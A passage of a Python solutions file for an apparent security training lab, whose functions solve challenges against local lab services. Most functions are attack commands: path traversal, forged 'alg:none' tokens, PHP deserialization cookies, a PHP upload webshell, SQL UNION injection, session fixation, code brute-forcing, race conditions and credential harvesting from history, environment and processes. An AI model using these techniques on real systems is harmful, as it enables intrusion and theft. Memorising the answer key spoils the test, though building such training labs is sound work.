  if (state.purpose !== purpose || state.user !== user) sendError(400, "The state is not valid");
  const age = Date.now() - state.time;
  if (age < 0 || age > MAX_AGE_SECONDS * 1000) sendError(400, "The state has expired");
  return state.content;
}
""",
    )
    edit_file(
        lab,
        "app/orders.mjs",
        ("import { addOrder, getItem }", "import { addOrder, getItem, rememberQuote }"),
        (
            '  const quote = open("quote", user.id, state);\n',
            '  const quote = open("quote", user.id, state);\n'
            + '  if (!(await rememberQuote(state))) sendError(409, "Ordered before");\n',
        ),
    )
    for objective in ("signature", "binding", "expiry"):
        assert is_met(lab, objective), objective
    assert not is_met(lab, "replay") and not is_met(lab, "contents")

    edit_file(
        lab,
        "app/orders.mjs",
        ("import { sendError }", 'import { randomUUID } from "node:crypto";\nimport { sendError }'),
        ("rememberQuote(state)", "rememberQuote(quote.id)"),
        (
            "  const quote = {\n    item: item.id,",
            "  const quote = {\n    id: randomUUID(),\n    item: item.id,",
        ),
        ("    cost: item.cost * quantity,\n    supplier: item.supplier,\n", ""),
        (
            "  const order = await addOrder({",
            "  const item = await getItem(quote.item);\n  const order = await addOrder({",
        ),
        ("margin: quote.total - quote.cost,", "margin: quote.total - item.cost * quote.quantity,"),
        ("supplier: quote.supplier,", "supplier: item.supplier,"),
    )
    return {}


def offensive_linux_001(lab: Lab) -> dict[str, str]:
    # The password is read from the script, so no command line carries it.
    found = lab.run("grep -rh ARCHIVE_PASSWORD ~/office")
    retired = lab.run("grep -rhi retired ~/office")
    minutes = lab.run(
        "pw=$(grep -oh 'HACKIN{[0-9a-f]*}' ~/office/scripts/backup.sh); "
        'openssl enc -d -aes-256-cbc -pbkdf2 -pass "pass:$pw" -in ~/office/vault/minutes.enc | tail -1'
    )
    return {"readable-password": found, "retired-password": retired, "vault-minutes": minutes}


def offensive_linux_002(lab: Lab) -> dict[str, str]:
    return {
        "environment-secret": lab.run("env | grep OFFICE_API_TOKEN"),
        "history-secret": lab.run("cat ~/.bash_history"),
        "alias-secret": lab.run("alias sales-login"),
    }


def offensive_linux_003(lab: Lab) -> dict[str, str]:
    token = lab.run("ps aux | grep -- --token")
    listing = lab.run("ps aux | grep http.server")
    port = re.search(r"http\.server (\d+)", listing)
    assert port, listing
    base = f"http://127.0.0.1:{port.group(1)}"
    return {
        "process-token": token,
        "forgotten-service": lab.run(f"curl -s {base}/status.txt"),
        "service-log": lab.run(f"curl -s {base}/logs/sync.log"),
    }


def offensive_nginx_001(lab: Lab) -> dict[str, str]:
    return {
        "git-config": lab.run("curl -s http://127.0.0.1:8080/.git/config"),
        "old-page": lab.run("curl -s http://127.0.0.1:8080/index.html.bak"),
        "env-file": lab.run("curl -s http://127.0.0.1:8080/.env"),
    }


def offensive_nginx_002(lab: Lab) -> dict[str, str]:
    host = "curl -s -H 'Host: test.tea.example' http://127.0.0.1:8080"
    return {
        "test-site": lab.run(f"{host}/"),
        "test-notes": lab.run(f"{host}/notes.txt"),
        "staff-page": lab.run(f"{host}/staff/"),
    }


def offensive_nginx_003(lab: Lab) -> dict[str, str]:
    return {
        "editor-note": lab.run("curl -si http://127.0.0.1:8080/ | grep -i x-editor"),
        "build-header": lab.run("curl -si http://127.0.0.1:8080/shop/ | grep -i x-build"),
        "internal-statistics": lab.run("curl -s http://127.0.0.1:8083/"),
    }


def offensive_apache_001(lab: Lab) -> dict[str, str]:
    # The configuration page also lists the realm, so only the note's line is taken.
    return {
        "config-dump": lab.run("curl -s http://127.0.0.1:8080/server-info | grep X-Archive-Note"),
        "error-page": lab.run("curl -s http://127.0.0.1:8080/missing"),
        "realm-name": lab.run("curl -si http://127.0.0.1:8080/office/ | grep -i www-auth"),
    }


def offensive_apache_002(lab: Lab) -> dict[str, str]:
    return {
        "press-draft": lab.run("curl -s http://127.0.0.1:8080/drafts/press-release.txt"),
        "archive-listing": lab.run("curl -s http://127.0.0.1:8080/drafts/archive/2019-notes.txt"),
        "review-comment": lab.run("curl -s http://127.0.0.1:8080/drafts/review.html"),
    }


def offensive_apache_003(lab: Lab) -> dict[str, str]:
    return {
        "post-office": lab.run("curl -s -X POST http://127.0.0.1:8080/office/index.html"),
        "post-payroll": lab.run("curl -s -X POST http://127.0.0.1:8080/office/payroll.txt"),
        "options-header": lab.run("curl -si -X OPTIONS http://127.0.0.1:8080/office/ | grep -i x-office"),
    }


def offensive_php_001(lab: Lab) -> dict[str, str]:
    return {
        "search-markup": lab.run("curl -sG --data-urlencode 'search=<b>' http://127.0.0.1:8080/"),
        "comment-picture": lab.run(
            "curl -s -d 'comment=<img src=x>' http://127.0.0.1:8080/comments >/dev/null; "
            "curl -s http://127.0.0.1:8080/comments"
        ),
        "search-quote": lab.run("curl -sG --data-urlencode 'search=x\"y' http://127.0.0.1:8080/"),
    }


def offensive_php_002(lab: Lab) -> dict[str, str]:
    return {
        "hidden-price": lab.run("curl -s -d 'price=1&quantity=2&discount=0&level=customer' http://127.0.0.1:8080/order"),
        "staff-level": lab.run("curl -s -d 'price=8&quantity=1&level=staff&discount=0' http://127.0.0.1:8080/order"),
        "free-order": lab.run("curl -s -d 'price=8&quantity=1&level=customer&discount=8' http://127.0.0.1:8080/order"),
    }


def offensive_php_003(lab: Lab) -> dict[str, str]:
    # The key comes from the report's error, so no command line carries a flag.
    report = "curl -sg 'http://127.0.0.1:8080/report?month=13'"
    return {
        "report-key": lab.run(report),
        "staff-note": lab.run(
            f"k=$({report} | grep -o 'HACKIN{{[0-9a-f]*}}' | head -1); "
            "curl -sg \"http://127.0.0.1:8080/staff?key=$k\""
        ),
        "support-reference": lab.run("curl -sg 'http://127.0.0.1:8080/staff?key=wrong'"),
    }


def offensive_postgresql_001(lab: Lab) -> dict[str, str]:
    base = "psql -w -h 127.0.0.1 -U support -d shop -At -c"
    return {
        "staff-note": lab.run(f'{base} "SELECT note FROM sales.staff_notes WHERE id = 2"'),
        "refund-case": lab.run(f'{base} "SELECT reason FROM sales.refunds WHERE id = 2"'),
        "loyalty-code": lab.run(f'{base} "SELECT note FROM sales.customers WHERE id = 1"'),
    }


def offensive_postgresql_002(lab: Lab) -> dict[str, str]:
    base = "psql -w -h 127.0.0.1 -U website -d shop -At -c"
    # The catalog is read first, as a player would, so that the tables are found from it.
    lab.run(f'{base} "SELECT table_name FROM information_schema.tables WHERE table_schema = \'archive\'"')
    return {
        "coupon-2019": lab.run(f'{base} "SELECT note FROM archive.coupons_2019"'),
        "coupon-spring": lab.run(f'{base} "SELECT note FROM archive.coupons_spring"'),
        "price-list": lab.run(f'{base} "SELECT note FROM archive.price_list_2018"'),
    }


def offensive_postgresql_003(lab: Lab) -> dict[str, str]:
    base = "psql -w -h 127.0.0.1 -U website -d shop -At -c"
    return {
        "budget-note": lab.run(f'{base} "SELECT note FROM accounting.budget"'),
        "salary-note": lab.run(f'{base} "SELECT note FROM accounting.salaries"'),
        "audit-tag": lab.run(f'{base} "SELECT note FROM accounting.invoices WHERE id = 1"'),
    }


def offensive_nodejs_001(lab: Lab) -> dict[str, str]:
    return {
        "debug-config": lab.run("curl -s http://127.0.0.1:8080/debug/config"),
        "debug-logs": lab.run("curl -s http://127.0.0.1:8080/debug/logs"),
        "debug-users": lab.run("curl -s http://127.0.0.1:8080/debug/users"),
    }


def offensive_nodejs_002(lab: Lab) -> dict[str, str]:
    return {
        "old-orders": lab.run("curl -s http://127.0.0.1:8080/api/v1/orders"),
        "old-user": lab.run("curl -s http://127.0.0.1:8080/api/v1/users/1"),
        "old-report": lab.run("curl -s http://127.0.0.1:8080/api/v1/report"),
    }


def offensive_nodejs_003(lab: Lab) -> dict[str, str]:
    login = "curl -s -X POST -H 'Content-Type: application/json' -d '{\"name\":\"lena\",\"password\":\"tea-garden-2026\"}' http://127.0.0.1:8080/login"
    token = f"t=$({login} | sed 's/.*\"token\":\"\\([^\"]*\\)\".*/\\1/')"
    return {
        "support-code": lab.run(login),
        # Only the note's field is printed, because the same answer also carries the support code.
        "internal-note": lab.run(f'{token}; curl -s -H "Authorization: Bearer $t" http://127.0.0.1:8080/me | grep -o \'internalNote[^,]*\''),
        "risk-note": lab.run(f'{token}; curl -s -H "Authorization: Bearer $t" http://127.0.0.1:8080/orders/2'),
    }


def intermediate_linux_001(lab: Lab) -> dict[str, str]:
    return {
        "group-audit": lab.run("cat ~/office/etc/group"),
        "clerks-ledger": lab.run("cat ~/records/ledger.txt"),
        "sudoers-copy": lab.run("cat ~/office/etc/sudoers.copy"),
    }


def intermediate_linux_002(lab: Lab) -> dict[str, str]:
    return {
        "rules-note": lab.run("curl -s http://jobs:9000/rules"),
        "signing-key": lab.run("curl -sg 'http://jobs:9000/run?job=report/../../private/key'"),
        "admin-notes": lab.run("curl -sg 'http://jobs:9000/run?job=report/../../private/notes'"),
    }


def intermediate_linux_003(lab: Lab) -> dict[str, str]:
    schedule = lab.run("curl -s http://jobs:9000/schedule")
    # The PUT answer carries no flag. The job's log shows the key after its next run.
    lab.run("curl -s -X PUT --data-binary 'cat /srv/jobs/private/key.txt' http://jobs:9000/programs/cleanup >/dev/null")
    return {
        "schedule-note": schedule,
        "replaced-program": lab.run("sleep 7; curl -s http://jobs:9000/logs/cleanup"),
        "program-review": lab.run("curl -s http://jobs:9000/programs/cleanup"),
    }


def intermediate_nginx_001(lab: Lab) -> dict[str, str]:
    base = "curl -s 'http://127.0.0.1:8080/public../private"
    return {
        "report": lab.run(f"{base}/report.txt'"),
        "key-notes": lab.run(f"{base}/keys/notes.txt'"),
        "staff-plan": lab.run(f"{base}/staff-plan.txt'"),
    }


def intermediate_nginx_002(lab: Lab) -> dict[str, str]:
    # The bot in the lab reads the pages with the office cookie, so the cache holds them.
    return {
        "account-page": lab.run("curl -si -H 'Cookie: session=guest-1' http://127.0.0.1:8080/account"),
        "messages-page": lab.run("curl -si -H 'Cookie: session=guest-1' http://127.0.0.1:8080/messages"),
        "security-page": lab.run("curl -si -H 'Cookie: session=guest-1' http://127.0.0.1:8080/security"),
    }


def intermediate_nginx_003(lab: Lab) -> dict[str, str]:
    unlock = lab.run("for i in $(seq -w 0 999); do curl -s \"http://127.0.0.1:8080/unlock?code=$i\"; done | grep -o 'Tag: .*'")
    lab.run("curl -s -c jar 'http://127.0.0.1:8080/unlock?code=482' >/dev/null")
    return {
        "unlock-code": unlock,
        "vault-index": lab.run("curl -s -b jar http://127.0.0.1:8080/vault/index.txt"),
        "vault-roster": lab.run("curl -s -b jar http://127.0.0.1:8080/vault/roster.txt"),
    }


def intermediate_apache_001(lab: Lab) -> dict[str, str]:
    return {
        "staff-index": lab.run("curl -s http://127.0.0.1:8080/staff/"),
        "payroll": lab.run("curl -s http://127.0.0.1:8080/staff/payroll.txt"),
        "roster": lab.run("curl -s http://127.0.0.1:8080/staff/roster.txt"),
    }


def intermediate_apache_002(lab: Lab) -> dict[str, str]:
    host = "curl -s -H 'Host: intranet.archive.example' http://127.0.0.1:8080"
    return {
        "intranet-home": lab.run(f"{host}/"),
        "minutes": lab.run(f"{host}/minutes.txt"),
        "contacts": lab.run(f"{host}/files/contacts.txt"),
    }


def intermediate_apache_003(lab: Lab) -> dict[str, str]:
    return {
        "office-index": lab.run("curl -s http://127.0.0.1:8080/office/"),
        "forms": lab.run("curl -s http://127.0.0.1:8080/office/forms.txt"),
        "roster": lab.run("curl -s http://127.0.0.1:8080/office/roster.txt"),
    }


def intermediate_php_001(lab: Lab) -> dict[str, str]:
    base = "curl -sg 'http://127.0.0.1:8080/?page="
    return {
        "signing-key": lab.run(f"{base}../secrets/key.txt'"),
        "staff-note": lab.run(f"{base}../secrets/staff.txt'"),
        "archive": lab.run(f"{base}../../data/archive.txt'"),
    }


def intermediate_php_002(lab: Lab) -> dict[str, str]:
    # The session id is sent once, and the office signs in with it; the later reads use the same id.
    cookie = "-b 'PHPSESSID=fixation-sid-0123456789abcdef'"
    lab.run("curl -s -d 'sid=fixation-sid-0123456789abcdef' http://127.0.0.1:8080/share >/dev/null; sleep 6")
    return {
        "members-page": lab.run(f"curl -s {cookie} http://127.0.0.1:8080/members"),
        "profile-note": lab.run(f"curl -s {cookie} http://127.0.0.1:8080/members/profile"),
        "shop-keys": lab.run(f"curl -s {cookie} http://127.0.0.1:8080/members/keys"),
    }


def intermediate_php_003(lab: Lab) -> dict[str, str]:
    accepted = lab.run(
        "printf '%s' '<?php echo \"ok\";' > /tmp/code.php; "
        "curl -s -F 'picture=@/tmp/code.php;type=image/png' http://127.0.0.1:8080/upload"
    )
    run = lab.run(
        "printf '%s' '<?php require \"/srv/private/config.php\"; echo RECEIPT_KEY;' > /tmp/run.php; "
        "curl -s -F 'picture=@/tmp/run.php;type=image/png' http://127.0.0.1:8080/upload >/dev/null; "
        "curl -s http://127.0.0.1:8080/pictures/run.php"
    )
    return {
        "accepted-upload": accepted,
        "run-upload": run,
        "scanner-note": lab.run("curl -s http://127.0.0.1:8080/uploads"),
    }


def _pg(user: str, sql: str, env: str = "") -> str:
    return f"{env}psql -w -h 127.0.0.1 -U {user} -d shop -At -c \"{sql}\""


def intermediate_postgresql_001(lab: Lab) -> dict[str, str]:
    env = "export PGPASSWORD=$(sed -n 's/.*password //p' ~/handover.txt | tr -d '.'); "
    return {
        "review-code": lab.run(_pg("dana", "SELECT note FROM sales.reports WHERE id = 1", env)),
        "refund-code": lab.run(_pg("dana", "SELECT body FROM support.mailbox WHERE id = 2", env)),
        "audit-tag": lab.run(_pg("dana", "SELECT note FROM accounting.payroll", env)),
    }


def intermediate_postgresql_002(lab: Lab) -> dict[str, str]:
    return {
        "customer-one": lab.run(_pg("website", "SELECT note FROM sales.customer_name(1)")),
        "vip-note": lab.run(_pg("website", "SELECT note FROM sales.customer_name(3)")),
        "function-tag": lab.run("psql -w -h 127.0.0.1 -U website -d shop -c '\\df+ sales.customer_name'"),
    }


def intermediate_postgresql_003(lab: Lab) -> dict[str, str]:
    return {
        "budget-code": lab.run(_pg("marketing", "SELECT note FROM accounting.budget")),
        "invoice-tag": lab.run(_pg("marketing", "SELECT note FROM accounting.invoices")),
        "salary-file": lab.run(_pg("marketing", "SELECT note FROM accounting.salaries")),
    }


def _node_token(user: str, password: str) -> str:
    return (
        f"t=$(curl -s -X POST -H 'Content-Type: application/json' -d '{{\"name\":\"{user}\",\"password\":\"{password}\"}}' "
        "http://127.0.0.1:8080/login | sed 's/.*\"token\":\"\\([^\"]*\\)\".*/\\1/'); "
    )


def intermediate_nodejs_001(lab: Lab) -> dict[str, str]:
    auth = _node_token("lena", "tea-garden-2026") + 'curl -s -H "Authorization: Bearer $t" http://127.0.0.1:8080'
    return {
        "other-order": lab.run(f"{auth}/orders/3"),
        "other-user": lab.run(f"{auth}/users/2"),
        "other-invoice": lab.run(f"{auth}/invoices/4"),
    }


def intermediate_nodejs_002(lab: Lab) -> dict[str, str]:
    token = (
        "h=$(printf '{\"alg\":\"none\"}' | base64 -w0 | tr '+/' '-_' | tr -d '='); "
        "p=$(printf '{\"sub\":\"lena\",\"role\":\"admin\"}' | base64 -w0 | tr '+/' '-_' | tr -d '='); "
        't="$h.$p."; '
    )
    return {
        "admin-orders": lab.run(f'{token}curl -s -H "Authorization: Bearer $t" http://127.0.0.1:8080/admin/orders'),
        "admin-report": lab.run(f'{token}curl -s -H "Authorization: Bearer $t" http://127.0.0.1:8080/admin/report'),
        "admin-account": lab.run(f'{token}curl -s -H "Authorization: Bearer $t" http://127.0.0.1:8080/admin/account'),
    }


def intermediate_nodejs_003(lab: Lab) -> dict[str, str]:
    def message(text: str) -> str:
        return (
            "m=$(curl -s http://127.0.0.1:8080/provider/last); "
            "body=$(echo \"$m\" | node -e 'let s=\"\";process.stdin.on(\"data\",d=>s+=d).on(\"end\",()=>process.stdout.write(JSON.parse(s).body))'); "
            "sig=$(echo \"$m\" | node -e 'let s=\"\";process.stdin.on(\"data\",d=>s+=d).on(\"end\",()=>process.stdout.write(JSON.parse(s).signature))'); "
            + text
        )
    replay = 'curl -s -X POST -H "payment-signature: $sig" -d "$body" http://127.0.0.1:8080/payments'
    return {
        "replay-note": lab.run(message(replay)),
        "vault-balance": lab.run(message(f"for i in $(seq 1 3); do {replay} >/dev/null; done; curl -s -H 'Authorization: Bearer lena' http://127.0.0.1:8080/vault")),
        "reserve-balance": lab.run(message(f"for i in $(seq 1 10); do {replay} >/dev/null; done; curl -s -H 'Authorization: Bearer lena' http://127.0.0.1:8080/vault/reserve")),
    }


def advanced_linux_001(lab: Lab) -> dict[str, str]:
    return {
        "first-access": lab.run("grep Accepted ~/office/log/auth.log | grep evidence"),
        "commands": lab.run("tail -1 ~/office/log/shell-history.txt"),
        "collected": lab.run("tail -1 ~/office/records/export-list.txt"),
    }


def advanced_linux_002(lab: Lab) -> dict[str, str]:
    return {
        "ssh-key": lab.run("cat ~/office/.ssh/authorized_keys"),
        "shell-start": lab.run("tail -3 ~/office/.bashrc"),
        "schedule": lab.run("cat ~/office/etc/cron.d/office-sync"),
    }


def advanced_linux_003(lab: Lab) -> dict[str, str]:
    return {
        "process-record": lab.run("cat ~/office/evidence/ps-snapshot.txt"),
        "connection": lab.run("cat ~/office/evidence/netstat.txt"),
        "file-check": lab.run("cat ~/office/evidence/exe-check.txt"),
    }


def advanced_nginx_001(lab: Lab) -> dict[str, str]:
    base = "curl -s -H 'X-Forwarded-For: 10.1.2.3' http://127.0.0.1:8080/office"
    return {
        "office-index": lab.run(f"{base}/"),
        "office-minutes": lab.run(f"{base}/minutes.txt"),
        "office-keys": lab.run(f"{base}/keys.txt"),
    }


def advanced_nginx_002(lab: Lab) -> dict[str, str]:
    # A TLS server stands in for the backend. Its setup prints nothing, and the visitor sends requests every few seconds.
    lab.run(
        "cd /tmp && openssl req -x509 -newkey rsa:2048 -nodes -keyout k.pem -out c.pem -days 1 -subj /CN=x >/dev/null 2>&1; "
        "cat > srv.py <<'PY'\n"
        "import http.server, ssl\n"
        "class H(http.server.BaseHTTPRequestHandler):\n"
        "    def do_GET(self):\n"
        "        with open('/tmp/headers.txt', 'a') as f: f.write(str(self.headers) + '\\n')\n"
        "        self.send_response(200); self.end_headers(); self.wfile.write(b'ok')\n"
        "    def log_message(self, *a): pass\n"
        "s = http.server.HTTPServer(('127.0.0.1', 8443), H)\n"
        "ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER); ctx.load_cert_chain('c.pem', 'k.pem')\n"
        "s.socket = ctx.wrap_socket(s.socket, server_side=True)\n"
        "s.serve_forever()\n"
        "PY\n"
        "(python3 srv.py >/dev/null 2>&1 &); sleep 15"
    )
    return {
        "captured-key": lab.run("grep -i x-internal-key /tmp/headers.txt | head -1"),
        "captured-cookie": lab.run("grep -i '^Cookie' /tmp/headers.txt | head -1"),
        "captured-token": lab.run("grep -i '^Authorization' /tmp/headers.txt | head -1"),
    }


def advanced_nginx_003(lab: Lab) -> dict[str, str]:
    base = "curl -s -H 'X-Report-Host: 127.0.0.1:8083' http://127.0.0.1:8080/reports"
    return {
        "internal-root": lab.run(f"{base}/"),
        "internal-orders": lab.run(f"{base}/orders"),
        "internal-keys": lab.run(f"{base}/keys"),
    }


def advanced_apache_001(lab: Lab) -> dict[str, str]:
    base = "curl -s http://127.0.0.2:8080/protected"
    return {
        "protected-index": lab.run(f"{base}/"),
        "protected-notes": lab.run(f"{base}/notes.txt"),
        "protected-keys": lab.run(f"{base}/keys.txt"),
    }


def advanced_apache_002(lab: Lab) -> dict[str, str]:
    base = "curl -s http://127.0.0.1:8080/press"
    return {
        "press-index": lab.run(f"{base}/"),
        "press-release": lab.run(f"{base}/release.txt"),
        "press-embargo": lab.run(f"{base}/embargo.txt"),
    }


def advanced_apache_003(lab: Lab) -> dict[str, str]:
    lab.run("cd /tmp && openssl req -x509 -newkey rsa:2048 -nodes -keyout me.key -out me.crt -days 1 -subj /CN=me >/dev/null 2>&1")
    base = "curl -sk --cert /tmp/me.crt --key /tmp/me.key https://127.0.0.1:8443/members"
    return {
        "members-index": lab.run(f"{base}/"),
        "members-minutes": lab.run(f"{base}/minutes.txt"),
        "members-keys": lab.run(f"{base}/keys.txt"),
    }


def advanced_php_001(lab: Lab) -> dict[str, str]:
    token = "t=$(printf '%s' \"$(( $(date +%s) / 60 ))|staff\" | md5sum | cut -d' ' -f1); "
    base = 'curl -s -H "Cookie: session=$t" http://127.0.0.1:8080/staff'
    return {
        "staff-home": lab.run(f"{token}{base}"),
        "staff-payroll": lab.run(f"{token}{base}/payroll"),
        "staff-keys": lab.run(f"{token}{base}/keys"),
    }


def advanced_php_002(lab: Lab) -> dict[str, str]:
    return {
        "admin-home": lab.run(
            "p=$(printf 'O:5:\"Prefs\":1:{s:7:\"isAdmin\";b:1;}' | base64 -w0); curl -s -H \"Cookie: prefs=$p\" http://127.0.0.1:8080/home"
        ),
        "vault-open": lab.run(
            "v=$(printf 'O:5:\"Vault\":1:{s:4:\"open\";b:1;}' | base64 -w0); curl -s -H \"Cookie: prefs=$v\" http://127.0.0.1:8080/vault"
        ),
        "private-archive": lab.run(
            "a=$(printf 'O:7:\"Archive\":1:{s:6:\"folder\";s:25:\"/srv/data/archive-private\";}' | base64 -w0); "
            "curl -s -H \"Cookie: prefs=$a\" http://127.0.0.1:8080/archive"
        ),
    }


def advanced_php_003(lab: Lab) -> dict[str, str]:
    base = "curl -sg 'http://127.0.0.1:8080/report?class="
    return {
        "staff-report": lab.run(f"{base}StaffReport'"),
        "backup-report": lab.run(f"{base}BackupReport'"),
        "audit-report": lab.run(f"{base}AuditReport'"),
    }


def _pg_adv(user: str, sql: str) -> str:
    return f"psql -w -h 127.0.0.1 -U {user} -d shop -At -c \"{sql}\""


def advanced_postgresql_001(lab: Lab) -> dict[str, str]:
    return {
        "archive-rows": lab.run(_pg_adv("website", "SELECT note FROM sales.archive_orders")),
        "other-shop": lab.run(_pg_adv("website", "SELECT note FROM sales.orders WHERE shop_id = 2")),
        "legacy-order": lab.run(_pg_adv("website", "SELECT note FROM sales.orders WHERE shop_id IS NULL")),
    }


def advanced_postgresql_002(lab: Lab) -> dict[str, str]:
    return {
        "view-shop-two": lab.run(_pg_adv("website", "SELECT note FROM sales.order_list WHERE shop_id = 2")),
        "view-shop-three": lab.run(_pg_adv("website", "SELECT note FROM sales.order_list WHERE shop_id = 3")),
        "view-review": lab.run("psql -w -h 127.0.0.1 -U website -d shop -c '\\dv+ sales.order_list'"),
    }


def advanced_postgresql_003(lab: Lab) -> dict[str, str]:
    return {
        "ledger-code": lab.run(_pg_adv("website", "SELECT * FROM sales.find_order('x'' UNION SELECT note FROM accounting.ledger --')")),
        "staff-tag": lab.run(_pg_adv("website", "SELECT * FROM sales.find_order('x'' UNION SELECT note FROM hr.notes --')")),
        "lookup-review": lab.run("psql -w -h 127.0.0.1 -U website -d shop -c '\\df+ sales.find_order'"),
    }


def _login(name: str, password: str, var: str) -> str:
    return (
        f"{var}=$(curl -s -X POST -H 'Content-Type: application/json' -d '{{\"name\":\"{name}\",\"password\":\"{password}\"}}' "
        f"http://127.0.0.1:8080/login | sed 's/.*\"token\":\"\\([^\"]*\\)\".*/\\1/'); "
    )


def advanced_nodejs_001(lab: Lab) -> dict[str, str]:
    # The chain is run in one line, so that only the last answer carries a flag.
    export = _login("lena", "tea-garden-2026", "L") + 'curl -s -H "Authorization: Bearer $L" http://127.0.0.1:8080/users/2/export'
    chain = (
        _login("lena", "tea-garden-2026", "L")
        + 'RT=$(curl -s -H "Authorization: Bearer $L" http://127.0.0.1:8080/users/2/export | sed \'s/.*"resetToken":"\\([^"]*\\)".*/\\1/\'); '
        + "curl -s -X POST -H 'Content-Type: application/json' -d \"{\\\"token\\\":\\\"$RT\\\",\\\"password\\\":\\\"new-admin-2027\\\"}\" http://127.0.0.1:8080/password/reset >/dev/null; "
        + _login("admin", "new-admin-2027", "A")
    )
    return {
        "export-note": lab.run(export),
        "admin-report": lab.run(chain + 'curl -s -H "Authorization: Bearer $A" http://127.0.0.1:8080/admin/report'),
        "admin-audit": lab.run(chain + 'curl -s -H "Authorization: Bearer $A" http://127.0.0.1:8080/admin/audit'),
    }


def advanced_nodejs_002(lab: Lab) -> dict[str, str]:
    login = _login("lena", "tea-garden-2026", "T")
    refill = 'curl -s -X POST -H "Authorization: Bearer $T" http://127.0.0.1:8080/refill >/dev/null; '
    buy = 'curl -s -X POST -H "Authorization: Bearer $T" -H \'Content-Type: application/json\' -d \'{"item":"Tea"}\' http://127.0.0.1:8080/purchase'
    return {
        "overdraft": lab.run(login + refill + f"{buy} & {buy} & wait"),
        "gift-card": lab.run(login + refill + "for i in 1 2 3 4 5 6; do " + buy + " >/dev/null & done; wait; curl -s -H \"Authorization: Bearer $T\" http://127.0.0.1:8080/giftcard"),
        "audit-tag": lab.run(login + refill + f"{buy} >/dev/null & {buy} >/dev/null & wait; curl -s -H \"Authorization: Bearer $T\" http://127.0.0.1:8080/ledger"),
    }


def advanced_nodejs_003(lab: Lab) -> dict[str, str]:
    h = "-H 'Authorization: Bearer lena'"
    def cookie_parts(extra: str) -> str:
        return (
            f"c=$(curl -si -X POST {h} -H 'Content-Type: application/json' -d '{{\"sku\":\"teapot\"}}' http://127.0.0.1:8080/basket/add | grep -i set-cookie | sed 's/.*basket=\\([^;]*\\).*/\\1/'); "
            "ITEMS=$(echo \"$c\" | cut -d. -f1); SIG=$(echo \"$c\" | cut -d. -f2); "
            f"{extra}"
        )
    def rest(json: str) -> str:
        return f"R=$(printf '%s' '{json}' | base64 -w0 | tr '+/' '-_' | tr -d '='); "
    return {
        "price-check": lab.run(cookie_parts(rest('{"total":1,"coupon":"","vip":false}') + f'curl -s -X POST {h} -H "Cookie: basket=$ITEMS.$SIG.$R" http://127.0.0.1:8080/checkout')),
        "vip-vault": lab.run(cookie_parts(rest('{"total":40,"coupon":"","vip":true}') + f'curl -s {h} -H "Cookie: basket=$ITEMS.$SIG.$R" http://127.0.0.1:8080/vault')),
        "staff-coupon": lab.run(cookie_parts(rest('{"total":40,"coupon":"STAFF","vip":false}') + f'curl -s -X POST {h} -H "Cookie: basket=$ITEMS.$SIG.$R" http://127.0.0.1:8080/checkout')),
    }


def offensive_lab(lab: Lab) -> dict[str, str]:
    lab.run(
        "mkdir -p /srv/offensive; touch /srv/offensive/complete /srv/offensive/evidence /srv/offensive/report"
    )
    return {}


SOLUTIONS: dict[str, Solution] = {
    "beginner-welcome-001": welcome,
    "beginner-linux-filesystem-001": linux_filesystem,
    "beginner-http-basics-001": http_basics,
    "beginner-sql-injection-001": sql_injection,
    "beginner-python-debug-pages-001": python_debug_pages,
    "intermediate-python-search-injection-001": python_search_injection,
    "advanced-linux-wildcard-injection-001": linux_wildcard_injection,
    "advanced-linux-argument-injection-001": linux_argument_injection,
    "advanced-linux-archive-symlink-001": linux_archive_symlink,
    "advanced-linux-path-filter-001": linux_path_filter,
    "advanced-linux-search-path-001": linux_search_path,
    "advanced-linux-quoting-001": linux_quoting,
    "advanced-linux-sourced-config-001": linux_sourced_config,
    "advanced-linux-log-forging-001": linux_log_forging,
    "advanced-linux-directory-search-001": linux_directory_search,
    "advanced-linux-group-membership-001": linux_group_membership,
    "beginner-linux-permissions-001": linux_permissions,
    "beginner-nginx-private-files-001": nginx_private_files,
    "beginner-apache-tidy-server-001": apache_tidy_server,
    "beginner-php-production-settings-001": php_production_settings,
    "beginner-postgresql-roles-001": postgresql_roles,
    "beginner-nodejs-input-validation-001": nodejs_input_validation,
    "beginner-linux-secret-storage-001": linux_secret_storage,
    "beginner-linux-service-exposure-001": linux_service_exposure,
    "beginner-nginx-virtual-hosts-001": nginx_virtual_hosts,
    "beginner-nginx-response-headers-001": nginx_response_headers,
    "beginner-php-output-escaping-001": php_output_escaping,
    "beginner-php-form-validation-001": php_form_validation,
    "beginner-nodejs-debug-endpoints-001": nodejs_debug_endpoints,
    "beginner-nodejs-response-fields-001": nodejs_response_fields,
    "intermediate-linux-account-audit-001": linux_account_audit,
    "intermediate-nginx-headers-and-limits-001": nginx_headers_and_limits,
    "intermediate-apache-access-rules-001": apache_access_rules,
    "intermediate-php-prepared-statements-001": php_prepared_statements,
    "intermediate-postgresql-connection-rules-001": postgresql_connection_rules,
    "intermediate-nodejs-authorization-001": nodejs_authorization,
    "intermediate-nginx-route-rules-001": nginx_route_rules,
    "intermediate-apache-virtual-hosts-001": apache_virtual_hosts,
    "intermediate-php-safe-input-001": php_safe_input,
    "intermediate-postgresql-schema-rights-001": postgresql_schema_rights,
    "intermediate-python-input-001": python_input,
    "intermediate-python-safe-input-001": python_safe_input,
    "intermediate-node-api-001": node_api,
    "advanced-linux-incident-response-001": linux_incident_response,
    "advanced-nginx-trust-boundaries-001": nginx_trust_boundaries,
    "advanced-apache-side-doors-001": apache_side_doors,
    "advanced-php-members-area-001": php_members_area,
    "advanced-postgresql-row-security-001": postgresql_row_security,
    "advanced-nodejs-distrustful-service-001": nodejs_distrustful_service,
    "advanced-linux-detection-rules-001": linux_detection_rules,
    "advanced-nginx-upstream-tls-001": nginx_upstream_tls,
    "advanced-nginx-proxy-isolation-001": nginx_proxy_isolation,
    "advanced-apache-rewrite-rules-001": apache_rewrite_rules,
    "advanced-php-dynamic-code-001": php_dynamic_code,
    "advanced-nodejs-signed-state-001": nodejs_signed_state,
    "beginner-offensive-linux-001": offensive_linux_001,
    "beginner-offensive-nginx-001": offensive_nginx_001,
    "beginner-offensive-apache-001": offensive_apache_001,
    "beginner-offensive-php-001": offensive_php_001,
    "beginner-offensive-postgresql-001": offensive_postgresql_001,
    "beginner-offensive-nodejs-001": offensive_nodejs_001,
    "beginner-offensive-linux-002": offensive_linux_002,
    "beginner-offensive-linux-003": offensive_linux_003,
    "beginner-offensive-nginx-002": offensive_nginx_002,
    "beginner-offensive-nginx-003": offensive_nginx_003,
    "beginner-offensive-apache-002": offensive_apache_002,
